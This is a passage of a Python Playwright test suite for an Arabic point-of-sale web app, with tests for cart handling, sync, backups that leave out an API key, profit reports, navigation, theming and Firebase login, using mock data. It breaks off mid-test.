    o = pg.evaluate("""()=>{saveUI({look:''});V.li=true;V.tab='pos';V.cart=[];V.q='';V.sa=false;render(true);$('#m').style.display='none';
      A.add({id:'a'});A.add({id:'b'});V.cart.push({id:null,n:'بند حر',p:1,q:1,c:0,cu:1});render(true);
      const q=()=>document.getElementById('q'),k=x=>q().dispatchEvent(new KeyboardEvent('keydown',{key:x,bubbles:true,cancelable:true})),
        rows=()=>[...document.querySelectorAll('#main .lines .ln')],L=()=>document.querySelector('#main .lines'),
        st=()=>[V.cart.map(l=>l.n).join('|'),V.sel,!!V.ck,L().classList.contains('ck'),rows().findIndex(r=>r.classList.contains('sel'))],o=[];
      V.sel=-1;render(true);k('Delete');o.push(V.cart.length);
      rows()[1].querySelector('.nm').click();o.push(st(),$('#m').style.display=='flex');
      k('ArrowDown');o.push(st());k('ArrowDown');o.push(V.sel);k('ArrowUp');o.push(V.sel);
      k('Delete');o.push(st());k('Delete');o.push(st());
      q().value='A1';q().dispatchEvent(new Event('input',{bubbles:true}));o.push(!!V.ck);k('Delete');o.push(V.cart.length);
      q().value='';q().dispatchEvent(new Event('input',{bubbles:true}));
      A.add({id:'b'});rows()[0].click();o.push(st());document.querySelector('#main .ph2 h3').click();o.push(st());
      rows()[1].click();k('Escape');o.push(st());k('ArrowUp');o.push(st());
      rows()[0].querySelector('.pbt').click();o.push($('#m').style.display=='flex');$('#npno').click();
      rows()[0].click();k('Delete');k('Delete');o.push([V.cart.length,!!V.ck,L().classList.contains('ck')]);return o}""")
    assert o == [3, ['قميص|بنطلون|بند حر', 1, True, True, 1], False,
                 ['قميص|بنطلون|بند حر', 2, True, True, 2], 2, 1,
                 ['قميص|بند حر', 1, True, True, 1], ['قميص', 0, True, True, 0],
                 False, 1,
                 ['قميص|بنطلون', 0, True, True, 0], ['قميص|بنطلون', 0, False, False, 0],
                 ['قميص|بنطلون', 1, False, False, 1], ['قميص|بنطلون', 0, False, False, 0],
                 True, [0, False, False]], o

@test('بند حر: السعر أو الوصف أو الكمية الفاضية ما بتمرق كصفر — النافذة بتضل مفتوحة بنفس اللي انكتب؛ والسعر السالب مرفوض، والصفر المكتوب مقبول')
def t_custom_blank(pg):
    r = pg.evaluate("""()=>{V.li=true;V.tab='pos';V.cart=[];render(true);const T=[];const ot=toast;toast=m=>T.push(m);
      document.querySelector('[data-a=custom]').click();const f=k=>document.querySelector('#m [data-k='+k+']'),
        st=()=>[$('#m').style.display,V.cart.length,T[T.length-1]||''];const o=[];
      f('n').value='تقصير بنطلون';f('p').value='';$('#ok').click();o.push(st(),f('n').value);
      f('p').value='-2';$('#ok').click();o.push(st());
      f('p').value='3';f('q').value='';$('#ok').click();o.push(st());
      f('n').value='';f('q').value='1';$('#ok').click();o.push(st());
      f('n').value='تقصير بنطلون';f('p').value='0';$('#ok').click();o.push(st(),V.cart[0]&&[V.cart[0].n,V.cart[0].p,V.cart[0].q,V.cart[0].c,!!V.cart[0].nc]);
      document.querySelector('[data-a=custom]').click();f('n').value='تضييق';f('p').value='2.5';f('q').value='2';f('c').value='1';$('#ok').click();
      o.push(V.cart[1]&&[V.cart[1].p,V.cart[1].q,V.cart[1].c,!!V.cart[1].nc]);toast=ot;V.cart=[];return o}""")
    assert r == [['flex', 0, 'اكتب السعر (صفر أو أكثر)'], 'تقصير بنطلون',
                 ['flex', 0, 'اكتب السعر (صفر أو أكثر)'],
                 ['flex', 0, 'اكتب الكمية'],
                 ['flex', 0, 'اكتب الوصف'],
                 ['none', 1, 'اكتب الوصف'], ['تقصير بنطلون', 0, 1, 0, True],
                 [2.5, 2, 1, False]], r

@test('تعديل فاتورة صندوقها مسكّر: «المتوقع كاش» بضل طارح مصاريف الصندوق (ما بيطلع عجز وهمي)')
def t_closed_edit_exp(pg):
    r = pg.evaluate("""()=>{V.li=true;V.tab='pos';render(true);A.add({id:'a'});A.commit({cash:15});
      put('expenses','bx1',{box:1,sh:'s1',amt:5,ts:Date.now(),note:'x'});const s=D.shifts.s1;
      put('shifts','s1',{...s,close:Date.now(),sum:closeSum('s1',{}),exp:s.oa+15-5,bxe:5});const e0=D.shifts.s1.exp;
      A.pinv();A.add({id:'a'});A.commit({cash:30});const sh=D.shifts.s1;V.pe=null;V.cart=[];return [e0,sh.sum.cash,sh.exp]}""")
    assert r == [10, 30, 25], r

@test('المزامنة وساعة الجهاز: التعديل الجديد بينرفع حتى لو ساعة الجهاز مأخّرة (ووقته من السيرفر عن طريق kv_batch)؛ التعديل القديم اللي إله تعديل أحدث ما بيختفي بصمت؛ والتغييرات بتنجاب من وقت السيرفر')
def t_sync_clock(pg):
    r = pg.evaluate(r"""async()=>{const w=ms=>new Promise(r=>setTimeout(r,ms));const calls=[],T=[],G=[],L=[];const ot=toast;toast=m=>T.push(m);
      const wm0=Date.now()-3600e3;localStorage.setItem('sbwm',String(wm0));localStorage.removeItem('sblost');
      const srv={data:{name:'srv'},updated_at:new Date(Date.now()+600e3).toISOString()};
      const mk=()=>{const st={ops:[]};const p=new Proxy(function(){},{get:(t,k)=>k=='then'?(ok)=>{const ms=st.ops.some(o=>o[0]=='maybeSingle'),gt=st.ops.find(o=>o[0]=='gt');
        if(ms)L.push(1);if(gt)G.push(gt[1][1]);ok({data:ms?srv:gt&&!st.ops.some(o=>o[0]=='range'&&o[1][0]>0)?[{coll:'clients',id:'c9',data:{name:'n9'},updated_at:new Date(wm0+5000).toISOString()}]:[],error:null})}:
        (...a)=>{st.ops.push([k,a]);return p},apply:()=>p});return p};
      const cl={rpc:async(fn,a)=>{calls.push([fn,a.p_ops.map(o=>o.t+':'+o.c+':'+o.id).join(),String(a.p_op)]);return{data:[],error:null}},
        from:()=>mk(),channel:()=>({on(){return this},subscribe(){return this}}),auth:{getSession:async()=>({data:{session:{}}})}};
      const R={cl,cfg:{}};window.SBR=R;sbQ.q=[];sbQ.ready=true;window.__noBatch=false;const db2=sbDb(R);let got=null;
      db2.collection('clients').onSnapshot(s=>{const d=s.docs.find(x=>x.id=='c1');got=d?d.data().name:null},()=>{});await w(300);
      sbQ.q=[{t:'set',c:'clients',id:'c1',o:{name:'new'},ts:Date.now()}];await sbFlush();
      const young=[calls.length,calls[0]&&calls[0][0],calls[0]&&calls[0][1],calls[0]&&calls[0][2][0],L.length,sbQ.q.length];
      sbQ.q=[{t:'del',c:'clients',id:'c1',ts:Date.now()-900e3}];await sbFlush();await w(50);
      const old=[calls.length,L.length,JSON.parse(localStorage.getItem('sblost')||'[]').length,T.some(m=>m.includes('تعديل أحدث')),got,sbQ.q.length];
      G.length=0;await R.delta(Date.now());const delta=[G[0]==new Date(wm0-180e3).toISOString(),+localStorage.getItem('sbwm')==wm0+5000];
      toast=ot;window.SBR=null;localStorage.removeItem('sbwm');localStorage.removeItem('sblost');return {young,old,delta}}""")
    assert r == {'young': [1, 'kv_batch', 'set:clients:c1', 's', 0, 0], 'old': [1, 1, 1, True, 'srv', 0],
                 'delta': [True, True]}, r

@test('مفتاح Gemini ما بيطلع بالنسخ الاحتياطية (ملف الكمبيوتر، السحابة، Firebase) وبضل بالإعدادات')
def t_bk_nokey(pg):
    r = pg.evaluate("""async()=>{D.meta.ai={k:'SECRET',m:'g'};const a=JSON.stringify(bkData()).includes('SECRET'),b=D.meta.ai.k;
      const fa=localStorage.getItem('fbauth2');localStorage.setItem('fbauth2','{"rt":"t"}');window.fbMirror({t:'set',c:'meta',id:'ai',o:D.meta.ai});const q=JSON.stringify(window.__fbx.Q()).includes('SECRET'),qn=window.__fbx.Q().some(o=>o.c=='meta'&&o.id=='ai');if(fa==null)localStorage.removeItem('fbauth2');
      let up=null;const S0=window.SBR;window.SBR={cl:{from:()=>({upsert:async r=>{up=r;return{error:null}},select:()=>({eq:async()=>({data:[],error:null})})})}};
      await doBackup('t');window.SBR=S0;const c=JSON.stringify(up).includes('SECRET'),m=up&&up.data.d.meta.ai.m;delete D.meta.ai;return [a,b,q,c,m,qn]}""")
    assert r == [False, 'SECRET', False, False, 'g', True], r

@test('السرعة: البيع بيرسم الشاشة مرتين بس مهما كان عدد المواد (كان رسمة لكل مادة)، والمخزون بينقص صح')
def t_sale_renders(pg):
    r = pg.evaluate("""()=>{V.li=true;V.tab='pos';render(true);D.items.c={name:'جاكيت',qty:5,price:30,cost:20,code:'C1'};D.items.d={name:'حزام',qty:5,price:8,cost:3,code:'D1'};
      D.items.f={name:'جرابات',qty:5,price:2,cost:1,code:'F1'};for(const x of ['a','b','c','d','f'])A.add({id:x});
      const r0=render;let n=0;render=(...a)=>{n++;return r0(...a)};A.commit({cash:tot()});render=r0;
      return [n,['a','b','c','d','f'].map(x=>D.items[x].qty).join(),V.quiet]}""")
    assert r == [2, '9,0,4,4,4', False], r

@test('ورقة إغلاق الصندوق المطبوعة فيها الكاش المعدود والفرق (عجز أو زيادة)، وبدون عدّ ما بيطلعوا')
def t_close_counted(pg):
    r = pg.evaluate(r"""()=>{const s={open:Date.now()-3600e3,close:Date.now(),oa:0,exp:10,cnt:8};const t=x=>{const d=document.createElement('div');d.innerHTML=closeHtml(x,'s1');return d.textContent};
      const a=t(s),b=t({...s,cnt:12.5}),c=t({...s,cnt:null});
      return [a.includes('Counted cash'),a.includes('Difference'),/Difference-2[.,]0+/.test(a.replace(/\s/g,'')),/Difference\+2[.,]50+/.test(b.replace(/\s/g,'')),c.includes('Counted cash')]}""")
    assert r == [True, True, True, True, False], r

@test('رقم الفاتورة الجاي بيشتغل مع عدد فواتير كبير كثير (150 ألف) — قبل كان يوقف')
def t_nextno_big(pg):
    r = pg.evaluate("""()=>{const B={};for(let i=1;i<=150000;i++)B['x'+i]={no:i,g:i,ts:i};B.r1={no:4,rs:1,ret:true,ts:1};const old=D.invs;D.invs=B;
      let o;try{o=[nextNo(),nextG(),retNo()]}catch(x){o=String(x)}D.invs=old;return o}""")
    assert r == [150001, 150001, 5], r

@test('الربح بمكان واحد: التقارير والأرباح والخسائر وأرباح المواد والموظفين والمساعد بيطلعوا نفس الرقم، وخصم الفاتورة القديمة (الحقل disc) بينطرح من الربح')
def t_profit_one(pg):
    r = pg.evaluate(r"""()=>{V.li=true;const R=x=>Math.round(x*1000)/1000,n=h=>{const d=document.createElement('div');d.innerHTML=h;const t=[...d.querySelectorAll('tr')].pop().querySelectorAll('th');return R(parseFloat(t[6].textContent.replace(/[^0-9.\-]/g,'')))};
      V.cart=[];A.add({id:'a'});A.add({id:'a'});V.disc={t:'v',v:3};A.commit({cash:27});                                   // خصم موزّع: 27 − 18 = 9
      put('invs','od1',{no:950,ts:Date.now()-60e3,sh:'s1',lines:[{id:'a',n:'قميص',q:1,p:15,c:9}],disc:3,total:12,pay:{cash:12}}); // خصم قديم: 12 − 9 = 3 (مش 6)
      put('invs','nc1',{no:951,ts:Date.now()-50e3,sh:'s1',lines:[{id:'q9',n:'بند حر',q:1,p:5}],total:5,pay:{cash:5}});      // بدون تكلفة (مادة مش بالمواد، فما بتنعبّى تكلفتها): 5
      V.cart=[];V.disc=null;V.ret=true;A.add({id:'b'});A.commit({cash:2.334});V.ret=false;                              // مرتجع: −1.334
      const d0=new Date();d0.setHours(0,0,0,0);const f=d0.getTime(),t=f+864e5,c=accCalc(f,t),day=tdy();
      V.af=day;V.at=day;V.ac='stf';const st=n(accBody());
      const itm=R(Object.values(c.items).reduce((s,x)=>s+x.s-x.c,0)),
        ai=AIT.sales_summary.f({from:day,to:day}).total.profit,
        aiItm=R(aiByItem(aiInvs({from:day,to:day})).reduce((s,x)=>s+x.prof,0));
      return [R(agg(f,t).profit),R(c.gp),itm,st,ai,aiItm]}""")
    assert r == [15.666] * 6, r

@test('الإعدادات (v318، v359): صفحة الإعدادات فيها أوامر النظام والصيانة كأيقونات بنفس ترتيب القائمة، صفحة القسم فيها أوامره بس، الأيقونة بتفتح شاشتها، الإعدادات من جوّا «سجل الحسابات» بترجع للأيقونات، والكاشير بيشوف بس المسموح إله')
def t_settings_grid(pg):
    r = pg.evaluate("""()=>{V.li=true;A.tab({id:'set'});render(true);const g=()=>[...document.querySelectorAll('#main .sng [data-a=sngo]')].map(b=>b.dataset.id);
      const want=SN.filter(x=>x[2]=='sys').flatMap(([,L])=>L.map(x=>x[0])).filter(k=>k!='set'&&snOk(k));const out=[g().join()==want.join(),g().length>10,!!document.querySelector('#main .rbp')];
      document.querySelector('#main .sng [data-id="@staffpg"]').click();out.push(V.tab,V.sv);
      snGo('set');out.push(V.tab,V.sv,g().join()==want.join());
      snGo('^stock');out.push(V.sg,g().includes('items'),g().includes('@pgset'));
      document.querySelector('#main .sng [data-id=items]').click();out.push(V.tab);
      put('meta','staff',{on:true,list:{k1:{name:'سامي',role:'cashier',active:true}}});V.staff={id:'k1',name:'سامي',role:'cashier'};
      A.tab({id:'set'});out.push(V.tab);V.tab='set';V.sv=null;render(true);
      out.push(g().join(),!!document.querySelector('#main .rbp'));return out}""")
    assert r == [True, True, True, 'set', 'staff', 'set', None, True, 'stock', True, False, 'items', 'items', '!lang,!keys', False], r

@test('الأقسام (v359، على نمط ERPJo): الشريط فيه الرئيسية والبيع والفواتير وزر لكل قسم، زر القسم بيفتح صفحة أيقوناته باسمه، بيتعلّم لما تكون بشاشة منه، الرئيسية فيها أزرار الأقسام، كروت Firebase بصفحة الإعدادات بس، والكاشير بيشوف بس أقسامه')
def t_sections(pg):
    r = pg.evaluate("""()=>{V.li=true;A.tab({id:'home'});render(true);const q=s=>document.querySelector(s),ids=s=>[...document.querySelectorAll(s)].map(b=>b.dataset.id).join(),
      tiles=()=>ids('#main .sng [data-a=sngo]'),out=[ids('#snv .snv-ri[data-id]'),ids('#main .hmc')];
      q('#snv .snv-ri[data-id="^sales"]').click();out.push(V.tab,V.sg,tiles(),q('#x35t,.x35h h1,.x35h b')?.textContent.includes('المبيعات')||document.title.includes('المبيعات')||/المبيعات/.test(q('.x35h')?.textContent||''),!!q('#snv .snv-ri.cur[data-id="^sales"]'));
      out.push(/Firebase/.test(q('#main').textContent));
      q('#main .sng [data-id=box]').click();out.push(V.tab,!!q('#snv .snv-ri.cur[data-id="^sales"]'));
      snGo('items');out.push(!!q('#snv .snv-ri.cur[data-id="^stock"]'),!q('#snv .snv-ri.cur[data-id="^sales"]'));
      snGo('pos');out.push(ids('#snv .snv-ri.cur'));
      snGo('^sys');out.push(V.sg,/Firebase/.test(q('#main').textContent));
      q('#main .hmc');A.tab({id:'home'});render(true);q('#main .hmc[data-id="^rep"]').click();out.push(V.sg,tiles());
      put('meta','staff',{on:true,list:{k1:{name:'سامي',role:'cashier',active:true}}});V.staff={id:'k1',name:'سامي',role:'cashier'};A.tab({id:'home'});render(true);
      out.push(ids('#snv .snv-ri[data-id]'),ids('#main .hmc'));snGo('^sales');out.push(tiles());return out}""")
    assert r == ['home,pos,inv,gv,crd,^sales,^stock,^rep,^sys', 'pos,^sales,^stock,^rep,^sys', 'set', 'sales', 'pos,inv,gv,crd,=ret,=sal,@invr,box,cl,arv', True, True,
                 False, 'box', True, True, True, 'pos', 'sys', True, 'rep', 'rep,acc,@kpipg,ai',
                 'home,pos,inv,gv,crd,^sales,^sys', 'pos,^sales,^sys', 'pos,inv,gv,crd,box,cl'], r

@test('الرجوع مع الأقسام (v362): من أي شاشة انفتحت من قسم بيرجع لنفس القسم (مش للإعدادات)، وبين قسمين، ومن مؤشر المبيعات حتى لو انفتح من الإعدادات، والكاشير ما بيعلق، وقسم بصفحة غير الإعدادات ما بيتجاوز الصلاحية')
def t_back_section(pg):
    r = pg.evaluate("""()=>{V.li=true;const st=()=>V.tab+':'+(V.sg||'')+':'+(V.sv||''),go=(...k)=>{A.tab({id:'home'});k.forEach(snGo);goBack();return st()};
      const out=[go('^stock','items'),go('^sales','^stock'),go('^sales','=sal'),go('^sales','@invr'),go('^stock','@rbnw'),go('^sys','@kpipg'),go('^sys','@staffpg')];
      put('meta','staff',{on:true,list:{k1:{name:'سامي',role:'cashier',active:true}}});V.staff={id:'k1',name:'سامي',role:'cashier'};
      out.push(go('^sales','box'));A.tab({id:'home'});out.push(document.querySelector('#main .hmc[data-id="^sys"] small').textContent);
      A.tab({id:'rep',sg:'rep'});out.push(V.tab);return out}""")
    assert r == ['set:stock:', 'set:sales:', 'set:sales:', 'set:sales:', 'set:stock:', 'set:rep:', 'set:sys:', 'set:sales:', 'اللغة واختصارات لوحة المفاتيح', 'home'], r

@test('القائمة الكاملة (v359، طلب إياد «زي أزرار الرئيسية»): بتبيّن بس الرئيسية والبيع والفواتير وأزرار الأقسام (مش كل الشاشات)، زر القسم بيفتح صفحته وبيتعلّم لما تكون بشاشة منه، البحث بيلاقي أي شاشة وبيخفي فعلاً اللي ما بيطابق، والكاشير بيشوف المسموح بس')
def t_snv_sections(pg):
    r = pg.evaluate("""()=>{V.li=true;A.tab({id:'home'});render(true);snSet(true);const q=s=>document.querySelector(s),vis=()=>[...document.querySelectorAll('#snv .snv-list .snv-i')].filter(b=>b.offsetParent).map(b=>b.dataset.id).join(),
      out=[vis()];snGo('items');out.push(vis(),q('#snv .snv-list .snv-i.cur')?.dataset.id);
      snFilter('فواتير');out.push(vis());snFilter('');out.push(vis());
      q('#snv .snv-list [data-id="^rep"]').click();out.push(V.tab,V.sg,q('#snv .snv-list .snv-i.cur')?.dataset.id);
      put('meta','staff',{on:true,list:{k1:{name:'سامي',role:'cashier',active:true}}});V.staff={id:'k1',name:'سامي',role:'cashier'};A.tab({id:'home'});render(true);out.push(vis());
      snGo('^sys');out.push(V.sg,[...document.querySelectorAll('#main .sng [data-a=sngo]')].map(b=>b.dataset.id).join(),/Supabase|Firebase/.test(q('#main').textContent));
      snSet(false);return out}""")
    assert r == ['home,pos,inv,gv,crd,^sales,^stock,^rep,^sys', 'home,pos,inv,gv,crd,^sales,^stock,^rep,^sys', '^stock', 'inv,=sal,@invr,buy', 'home,pos,inv,gv,crd,^sales,^stock,^rep,^sys',
                 'set', 'rep', '^rep', 'home,pos,inv,gv,crd,^sales,^sys', 'sys', '!lang,!keys', False], r

@test('زجاج سائل (v317): الأزرار وأزرار البيع والدفع والقائمة الجانبية فيها لمعة وحافة ضوء بالنهاري والليلي، والضو بيلحق الماوس، والعدسة بتشتغل بس مع lgx')
def t_liquid_glass(pg):
    out = []
    for look in ['', 'dk']:
        pg.evaluate("""l=>{saveUI({look:l});V.li=true;V.ret=false;A.tab({id:'pos'});A.add({id:'a'});render(true);
          const b=document.createElement('button');b.id='lgt';b.textContent='x';b.style.cssText='position:fixed;top:220px;left:50%;z-index:99999';document.getElementById('main').appendChild(b)}""", look)
        pg.wait_for_timeout(300)
        bx = pg.query_selector('#lgt').bounding_box()
        pg.mouse.move(bx['x'] + 5, bx['y'] + 5); pg.wait_for_timeout(150)
        out.append(pg.evaluate("""()=>{const c=s=>{const e=document.querySelector(s);return e?getComputedStyle(e):{}},b=c('#lgt'),q=c('.pr .co'),qb=c('.qa [data-a=close]'),r=c('.snv-rail'),
          lx=document.documentElement.classList.contains('lgx');
          return [/linear-gradient/.test(b.backgroundImage),/inset/.test(b.boxShadow),/radial-gradient.*linear-gradient.*linear-gradient/.test(q.backgroundImage),
            /linear-gradient/.test(r.backgroundImage),/inset/.test(r.boxShadow),!!document.getElementById('lgt').style.getPropertyValue('--mx'),
            lx==!!document.getElementById('lgf'),lx==/url/.test(c('.snv-panel').backdropFilter)&&r.backdropFilter=='none'&&qb.backdropFilter=='none']}"""))
    assert out == [[True] * 8] * 2, out

@test('التقارير (v319): التقارير والمحاسبة ومؤشر المبيعات والفواتير حسب التاريخ بتفتح فاضية، وما بيطلع شي إلا بعد ما تختار الفترة (من/إلى) وتختار التقرير أو «عرض»')
def t_reports_pick(pg):
    r = pg.evaluate("""()=>{V.li=true;V.cart=[];A.add({id:'a'});A.commit({cash:15});const q=s=>document.querySelector(s),day=tdy(),hint=s=>/اختر الفترة/.test(q(s).textContent),out=[];
      V.tab='rep';render(true);out.push(V.rf||'',q('#main #rf').value,hint('#main'));
      q('#main [data-a=rv][data-id=sum]').click();out.push(V.rv||null);
      V.rf=day;V.rt=day;q('#main [data-a=rv][data-id=sum]').click();out.push(V.rv,!/اختر/.test(q('#rr').textContent));
      V.tab='acc';render(true);out.push(V.af||'',hint('#acr'),!!q('#main [data-a=acct].pri'));
      q('#main [data-a=acct][data-id=sal]').click();out.push(V.ac||null);
      q('#main [data-a=acct][data-id=pos]').click();out.push(V.ac,/المخزون/.test(q('#acr').textContent));
      V.af=day;V.at=day;q('#main [data-a=acct][data-id=sal]').click();out.push(V.ac,!!q('#acr table'));
      V.tab='set';render(true);A.kpipg();out.push(hint('#kpb'),!q('#kpb .kgrid'));
      /* v323: الفترة السريعة بتعرض المؤشر فوراً */ A.kpp({id:'7'});out.push(!!q('#kpb .kgrid'));A.kpgo();out.push(!!q('#kpb .kgrid'));
      A.invr();out.push(hint('#rl'),!q('#rl .row'));V.idt=day;V.idt2=day;A.igo();out.push(!!q('#rl .row'));return out}""")
    assert r == ['', '', True, None, 'sum', True, '', True, False, None, 'pos', True, 'sal', True, True, True, True, True, True, True, True], r

@test('تبديل الثيم (v320): زر الليلي/النهاري جنب زر اللغة بالرئيسية؛ الكبسة بتبدّل الثيم بدايرة بتكبر من الزر (View Transitions)، ومع تقليل الحركة بيتبدّل فوراً، والاختيار بينحفظ')
def t_theme_circle(pg):
    r = pg.evaluate("""()=>{V.li=true;V.tab='home';render(true);const q=s=>document.querySelector(s),l=q('#main [data-a=lang]'),t=q('#main [data-a=thsw]');
      window.__vt=0;window.__vtA=[];const o=document.startViewTransition.bind(document);document.startViewTransition=f=>{__vt++;return o(f)};
      const oa=Element.prototype.animate;Element.prototype.animate=function(k,op){if(op&&op.pseudoElement)__vtA.push(op.pseudoElement+' '+(k.clipPath||[]).join('|'));return oa.call(this,k,op)};
      const out=[!!l,!!t,!!l&&l.nextElementSibling==t,t&&t.getAttribute('aria-checked'),!!(t&&t.querySelector('svg'))];
      t.click();out.push(__vt,document.documentElement.classList.contains('thx'));return out}""")
    pg.wait_for_timeout(1200)
    r2 = pg.evaluate("""()=>{const t=document.querySelector('#main [data-a=thsw]');return [UI().look,document.documentElement.dataset.look||'',localStorage.getItem('look'),t.getAttribute('aria-checked'),t.title,
      __vtA.length==1&&/view-transition-new\\(root\\) circle\\(0% at .*\\|circle\\(150% at /.test(__vtA[0]),document.documentElement.classList.contains('thx')]}""")
    pg.emulate_media(reduced_motion='reduce')
    r3 = pg.evaluate("""()=>{document.querySelector('#main [data-a=thsw]').click();const a=[UI().look,__vt];A.snnight();a.push(UI().look,__vt);return a}""")
    assert (r, r2, r3) == ([True, True, True, 'false', True, 1, True], ['dk', 'dk', 'dk', 'true', 'الوضع النهاري', True, False], ['', 1, 'dk', 1]), (r, r2, r3)

@test('أيقونة البرنامج (v350): فاتورة زجاجية عليها S بيضا بالنص على خلفية سكني — علامة المتصفح 64×64 والأيقونات بمقاساتها الصح')
def t_app_icon(pg):
    r = pg.evaluate("""async()=>{const l=document.querySelector('link[rel=icon]'),im=new Image();im.src=l.href;await im.decode();
      const c=document.createElement('canvas');c.width=c.height=64;const x=c.getContext('2d');x.drawImage(im,0,0);const d=x.getImageData(0,0,64,64).data;let g=0,n=0;
      for(let i=0;i<d.length;i+=4){if(d[i+3]<200)continue;n++;if(d[i+1]>d[i]+20&&d[i+1]>d[i+2])g++}
      let cw=0;for(let y=24;y<44;y++)for(let x=24;x<40;x++){const j=(y*64+x)*4;if(Math.min(d[j],d[j+1],d[j+2])>215)cw++}
      const sz=await Promise.all(['icon-192.png','icon-512.png','icon-maskable-512.png'].map(s=>{const m=new Image();m.src=s;return m.decode().then(()=>m.naturalWidth+'x'+m.naturalHeight,()=>'-')}));
      return [l.type,im.naturalWidth+'x'+im.naturalHeight,g/n<0.4&&cw/320>0.35,document.querySelector('link[rel=apple-touch-icon]').getAttribute('href'),sz]}""")
    man = json.loads((HTML.parent / 'manifest.webmanifest').read_text(encoding='utf-8'))
    icons = [(i['src'], i['sizes'], i.get('purpose', '')) for i in man['icons']]
    assert (r, icons) == (['image/png', '64x64', True, 'icon-192.png', ['192x192', '512x512', '512x512']],
                          [('icon-192.png', '192x192', ''), ('icon-512.png', '512x512', ''), ('icon-maskable-512.png', '512x512', 'maskable')]), (r, icons)

@test('Firebase باتجاه واحد (v338): المطابقة ما بتكتب ولا بتمسح على Supabase أبداً، والأحدث بـ Firebase بينعد بس، وما في قراءة من Firebase')
def t_fb_oneway(pg):
    r = pg.evaluate(r"""async()=>{const now=Date.now(),sw=[],fw=[];
      const srows=[{coll:'items',id:'a',data:{name:'old'},updated_at:new Date(now-120e3).toISOString()},{coll:'items',id:'c',data:{name:'onlyS'},updated_at:new Date(now-60e3).toISOString()}];
      const chain=()=>{const p=new Proxy(function(){},{get:(t,k)=>k=='then'?(ok)=>ok({data:srows,error:null}):k=='upsert'||k=='delete'?(...a)=>{sw.push(k);return p}:(...a)=>p,apply:()=>p});return p};
      const doc=(c,id,o,u)=>({document:{name:'R/'+c+'/'+id,fields:{d:{stringValue:JSON.stringify(o)},u:{integerValue:String(u)}}}});
      const F={items:[doc('items','a',{name:'newF'},now-30e3),doc('items','b',{name:'onlyF'},now-20e3)]};
      const x0=window.__fbx,S0=window.SBR,ls=localStorage.getItem('fbseed'),fa=localStorage.getItem('fbauth2');localStorage.setItem('fbseed','1');localStorage.setItem('fbauth2','{"rt":"t"}');localStorage.setItem('xsync',String(now-600e3));
      window.__fbx={ROOT:'R',enc:encodeURIComponent,Q:()=>[],req:async(path,opt)=>{const b=JSON.parse(opt.body);
        if(/:commit$/.test(path)){fw.push(...b.writes.map(w=>w.update?w.update.name:'del:'+w.delete));return{}}
        return F[b.structuredQuery.from[0].collectionId]||[]}};
      window.SBR={cl:{from:()=>chain()}};sbQ.q=[];window.SBOFF=false;const ot=toast;let msg='';toast=m=>msg=m;
      await window.xsync(true);toast=ot;window.__fbx=x0;window.SBR=S0;if(ls==null)localStorage.removeItem('fbseed');if(fa==null)localStorage.removeItem('fbauth2');
      return [sw.length,fw,xsInfo().newer,typeof window.fbLoad,/أحدث/.test(msg)]}""")
    assert r == [0, ['R/items/c'], 2, 'undefined', True], r

@test('دخول Firebase لحاله (v348): بدون دخول ما في طابور ولا كلمة سر محفوظة؛ الدخول بيحفظ الجلسة بس، نسخة التجربة ما بتبعت إشي، والجلسة الخربانة بتنمسح')
def t_fb_login(pg):
    r = pg.evaluate(r"""async()=>{const out={},sc=localStorage.getItem('sbcfg'),f0=window.fetch,ot=toast;let msg=[];toast=m=>msg.push(m);
      localStorage.removeItem('fbauth2');localStorage.setItem('sbcfg',JSON.stringify({url:'https://x.supabase.co',key:'k',users:1}));
      const q0=__fbx.Q().length;fbMirror({t:'set',c:'items',id:'zz1',o:{name:'x'}});
      out.off=[fbCan(),__fbx.Q().length-q0];
      let er='';try{await __fbx.req(__fbx.ROOT+'/_sys/seed',{method:'GET'})}catch(x){er=x.message}out.er=/بطاقة Firebase/.test(er);
      const calls=[];let mode='ok';
      window.fetch=async(u,o)=>{calls.push([String(u),o&&o.body]);
        if(/signInWithPassword/.test(u))return{json:async()=>mode=='ok'?{idToken:'ID1',refreshToken:'RT1',expiresIn:'3600'}:{error:{message:'INVALID_LOGIN_CREDENTIALS'}}};
        if(/securetoken/.test(u))return{json:async()=>({error:{message:'TOKEN_EXPIRED'}})};
        return{ok:true,status:200,json:async()=>({})}};
      const box=document.createElement('div');box.innerHTML='<input id=fbem value="shop@x.com"><input id=fbpw value="secret99">';document.body.appendChild(box);
      mode='bad';await A.fblogin();out.bad=[fbCan(),localStorage.getItem('fbauth2')];
      mode='ok';await A.fblogin();const a=JSON.parse(localStorage.getItem('fbauth2'));
      out.ok=[fbCan(),a.rt,JSON.stringify(localStorage).includes('secret99'),JSON.parse(calls[1][1]).email,msg.some(m=>/تم الدخول/.test(m))];
      window.STAGING=true;fbMirror({t:'set',c:'items',id:'zz3',o:{name:'s'}});out.stg=[fbCan(),fbOn(),__fbx.Q().some(o=>o.id=='zz3')];delete window.STAGING;
      fbMirror({t:'set',c:'items',id:'zz2',o:{name:'y'}});out.q=__fbx.Q().some(o=>o.id=='zz2');
      /* الجلسة خربت: بتنمسح والكرت بيرجع يطلب الدخول */
      a.exp=0;localStorage.setItem('fbauth2',JSON.stringify(a));let er2='';try{await __fbx.req(__fbx.ROOT+'/_sys/seed',{method:'GET'})}catch(x){er2=x.message}
      out.exp=[localStorage.getItem('fbauth2'),fbCan(),/بطاقة Firebase/.test(er2)];
      window.fetch=f0;toast=ot;box.remove();localStorage.removeItem('fbauth2');if(sc==null)localStorage.removeItem('sbcfg');else localStorage.setItem('sbcfg',sc);
      return out}""")
    assert r['off'] == [False, 0], r
    assert r['er'] is True, r
    assert r['bad'] == [False, None], r
    assert r['ok'] == [True, 'RT1', False, 'shop@x.com', True], r
    assert r['stg'] == [True, False, False], r
    assert r['q'] is True, r
    assert r['exp'] == [None, False, True], r

@test('حساب لكل موظف: الدخول والصلاحيات والرفع عبر kv_batch2 (v339)')
def t_staff_cloud(pg):
    r = pg.evaluate(r"""async()=>{const out={};const ot=toast;let msg=[];toast=m=>msg.push(m);
      out.off=[STF.on(),staffOn()];
      localStorage.setItem('sbcfg',JSON.stringify({url:'https://x.supabase.co',key:'k',users:1}));
      out.on=[STF.on(),staffOn(),ROLES.cashier.p.includes('ret')];
      out.em=[await STF.emailOf('  Iyad   ALHOTARI '),await STF.emailOf('iyad alhotari')];
      V.staff={id:'u1',name:'س',role:'cashier',perms:['sale','ret']};out.can=[can('ret'),can('sale'),can('set'),can('del')];
      let cb=0;cdel('حذف',()=>cb++);out.cdel=cb;
      /* الدخول بالنت */
      let si=null,mode='ok';
